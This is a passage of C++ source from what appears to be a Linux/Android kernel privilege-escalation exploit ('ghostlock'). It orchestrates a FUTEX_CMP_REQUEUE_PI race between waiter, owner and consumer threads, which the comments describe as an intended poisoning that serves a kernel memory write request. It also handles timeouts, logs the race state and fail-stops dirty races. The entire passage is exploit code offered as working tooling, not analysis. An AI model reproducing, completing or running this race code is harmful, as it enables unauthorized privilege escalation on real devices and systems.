    armed_target_word.store(__atomic_load_n(&target_futex, __ATOMIC_RELAXED));
    armed_chain_word.store(__atomic_load_n(&chain_futex, __ATOMIC_RELAXED));
    errno = 0;
    long rq = support::futex_op(&wait_futex, FUTEX_CMP_REQUEUE_PI, 1,
                                reinterpret_cast<void *>(1),
                                &target_futex, 0);
    /* pass6.8 (DIAGNOSIS13 §3): stamp the requeue-issue time for the owner
     * timeline's requeue -> owner_chain_done delta. */
    requeue_issued_us.store(support::trial_now_us());
    pr_info("[route] CMP_REQUEUE_PI ret=%ld errno=%d; waiting route_done\n",
            rq, errno);
    support::trial_stage("requeue_pi_issued");
    support::trial_futex_snap("post_requeue", &wait_futex, &target_futex,
                              &chain_futex);
    requeue_errno.store(rq < 0 ? errno : 0);
    requeue_ret.store(rq);
    if (rq < 0) {
        /* Failure snapshot, key=value. errno 35 (EDEADLK) is the intended
         * poison per the owner-takes-chain-futex-first ordering; the dump
         * records the word values and flags that prove the precondition
         * chain on failed launches. */
        pr_info("[route] requeue_diag ret=%ld errno=%d wait_futex=%u "
                "target_futex=%u chain_futex=%u waiter_parked=%d "
                "owner_chain_done=%d consumer_inflight=%d pi_blocked_on=%d "
                "elapsed_ms=%lld\n",
                rq, errno, wait_futex, target_futex, chain_futex,
                waiter_waiting.load(), owner_chain_done.load(),
                consumer_inflight.load(), errno == EDEADLK ? 1 : 0,
                elapsed_since_ms(run_start_ms.load()));
    }
    /* route_done wait is bounded by the profile (race_route_done_timeout_ms,
     * default 12 s). A route that stalls in the race window (observed when
     * the Shizuku log pipe applied backpressure) times out here, logs the
     * race state and maps to ROUTE_DIRTY_FAILURE; the caller answers that
     * with fail_stop_dirty_race() (exit 70), so the W1/W2/W3 stages are
     * never reached and the dead process takes its PI workers with it. */
    struct timespec wait_started{};
    SYSCHK(clock_gettime(CLOCK_MONOTONIC, &wait_started));
    const double timeout_ms = static_cast<double>(
        session::g_exploit_session.profile.race_route_done_timeout_ms());
    while (!route_done.load()) {
        if (runtime_time::runtime_elapsed_ms(&wait_started) >= timeout_ms) {
            /* Timeout snapshot, key=value: a stall that does not panic
             * still leaves the last race state in the fsynced trace log. */
            pr_info("[route] route_done_timeout requeue_errno=%d wait_futex=%u "
                    "target_futex=%u chain_futex=%u waiter_parked=%d "
                    "owner_chain_done=%d consumer_calls=%d "
                    "consumer_inflight=%d pi_blocked_on=%d timeout_ms=%u "
                    "elapsed_ms=%lld\n",
                    requeue_errno.load(), wait_futex, target_futex, chain_futex,
                    waiter_waiting.load(), owner_chain_done.load(),
                    consumer_calls.load(), consumer_inflight.load(),
                    requeue_errno.load() == EDEADLK ? 1 : 0,
                    static_cast<uint32_t>(timeout_ms),
                    elapsed_since_ms(run_start_ms.load()));
            return route::RouteStatus{
                .code = route::ROUTE_DIRTY_FAILURE,
                .step = 21,
                .error_number = ETIMEDOUT,
            };
        }
        usleep(session::g_exploit_session.profile.race_state_poll_interval_us());
    }
    const route::RouteStatus status = route_status;
    const int32_t calls = consumer_calls.load();
    const int32_t success = consumer_success.load();
    pr_info("[route] route_done status=%d clean=%d/%d step=%d errno=%d "
            "calls=%d success=%d\n", status.code, status.userspace_clean,
            status.kernel_disarmed, status.step, status.error_number,
            calls, success);
    return outcome_with_counters(status, calls, success);
}

namespace ghostlock::race {
    /* Create, synchronize, stop and join one explicitly owned PI race. */
    Status run_main_route_threads(const memory::WriteRequest &request) {
        reset_main_route_state();
        pr_info("[route] creating waiter/owner/consumer\n");
        int32_t error = session::g_exploit_session.race.start_threads(
            waiter_thread, owner_thread, consumer_thread, &request);
        if (error) {
            if (session::g_exploit_session.race.route_status.code ==
                route::ROUTE_DIRTY_FAILURE) {
                support::fail_stop_dirty_race(
                    "partial PI worker startup cleanup", error);
            }
            session::g_exploit_session.race.route_status = route::RouteStatus{
                .code = route::ROUTE_DIRTY_FAILURE,
                .step = 20,
                .error_number = error,
            };
            pr_warning("PI race thread creation failed errno=%d\n", error);
            return 0;
        }
        support::trial_stage("route_threads_created");
        support::trial_futex_snap("threads_created",
                                  &session::g_exploit_session.race.wait_futex,
                                  &session::g_exploit_session.race.target_futex,
                                  &session::g_exploit_session.race.chain_futex);
        route::RouteStatus status = session::g_exploit_session.race.run();
        support::trial_stage("route_done");
        if (status.code == route::ROUTE_DIRTY_FAILURE) {
            support::fail_stop_dirty_race("route_done deadline", status.error_number);
        }
        session::g_exploit_session.race.request_stop();
        const int32_t join_error = session::g_exploit_session.race.join();
        if (join_error != 0) {
            support::fail_stop_dirty_race("PI worker join", join_error);
        }
        pr_info("[route] threads joined\n");
        support::trial_stage("route_threads_joined");
        support::trial_futex_snap("threads_joined",
                                  &session::g_exploit_session.race.wait_futex,
                                  &session::g_exploit_session.race.target_futex,
                                  &session::g_exploit_session.race.chain_futex);
        return status.code == route::ROUTE_OK;
    }
} // namespace ghostlock::race
